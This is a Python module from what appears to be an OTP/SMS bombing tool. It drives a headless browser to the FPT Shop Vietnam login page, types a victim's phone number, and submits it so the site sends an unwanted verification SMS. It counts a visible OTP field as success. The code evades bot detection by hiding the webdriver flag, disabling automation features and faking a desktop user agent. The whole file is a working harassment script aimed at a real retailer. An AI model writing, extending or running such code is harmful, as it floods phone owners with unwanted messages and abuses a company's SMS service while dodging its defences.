"""
FPT Shop VN OTP spammer — Browser automation with Playwright.
Detects success by checking if OTP input field appears after phone submission.
"""
import time
import random
from loguru import logger
from src.base import BaseSpammer

try:
    from playwright.sync_api import sync_playwright
    HAS_PLAYWRIGHT = True
except ImportError:
    HAS_PLAYWRIGHT = False


class FptShopSpammer(BaseSpammer):
    name = "FPTShop"
    country = "VN"

    _LOGIN_URL = "https://fptshop.com.vn/dang-nhap"

    @staticmethod
    def _format_phone(phone: str) -> str:
        if phone.startswith("+84"):
            return "0" + phone[3:]
        if phone.startswith("84") and len(phone) > 9:
            return "0" + phone[2:]
        return phone

    def send(self, phone: str) -> bool:
        if not HAS_PLAYWRIGHT:
            return False
        formatted = self._format_phone(phone)
        try:
            with sync_playwright() as p:
                browser = p.chromium.launch(
                    headless=True,
                    args=["--no-sandbox", "--disable-blink-features=AutomationControlled"],
                )
                ctx = browser.new_context(
                    user_agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36",
                    locale="vi-VN", viewport={"width": 1280, "height": 720},
                )
                ctx.add_init_script("Object.defineProperty(navigator,'webdriver',{get:()=>undefined})")
                page = ctx.new_page()

                page.goto(self._LOGIN_URL, wait_until="domcontentloaded", timeout=20000)
                time.sleep(3)

                # Screenshot before to debug
                page.screenshot(path="logs/fptshop_debug.png")

                # Find phone input
                inp = page.locator("input[type='tel'], input[placeholder*='Số điện thoại'], input[placeholder*='phone'], input[name='phone'], input[name='username']").first
                if inp.count() == 0:
                    inp = page.locator("input[type='text']").first
                if inp.count() == 0 or not inp.is_visible():
                    browser.close()
                    return False

                inp.click()
                for ch in formatted:
                    inp.press(ch)
                    time.sleep(random.uniform(0.04, 0.10))
                time.sleep(1)

                # Click submit
                for sel in ["button:has-text('Tiếp tục')", "button:has-text('Đăng nhập')", "button:has-text('Gửi mã')", "button:has-text('Xác nhận')", "button[type='submit']"]:
                    btn = page.locator(sel).first
                    if btn.count() > 0 and btn.is_visible():
                        try:
                            btn.click(timeout=3000)
                            break
                        except Exception:
                            continue

                time.sleep(5)

                # Check if OTP input appeared — the REAL success indicator
                otp_selectors = [
                    "input[placeholder*='OTP']",
                    "input[placeholder*='Mã xác']",
                    "input[placeholder*='mã xác']",
                    "input[placeholder*='Nhập mã']",
                    "input[maxlength='6']",
                    "input[maxlength='4']",
                ]
                otp_found = False
                for sel in otp_selectors:
                    el = page.locator(sel).first
                    if el.count() > 0 and el.is_visible():
                        otp_found = True
                        break

                page.screenshot(path="logs/fptshop_after.png")
                browser.close()
                return otp_found
        except Exception as e:
            logger.debug(f"[{self.name}] Error: {e}")
            return False
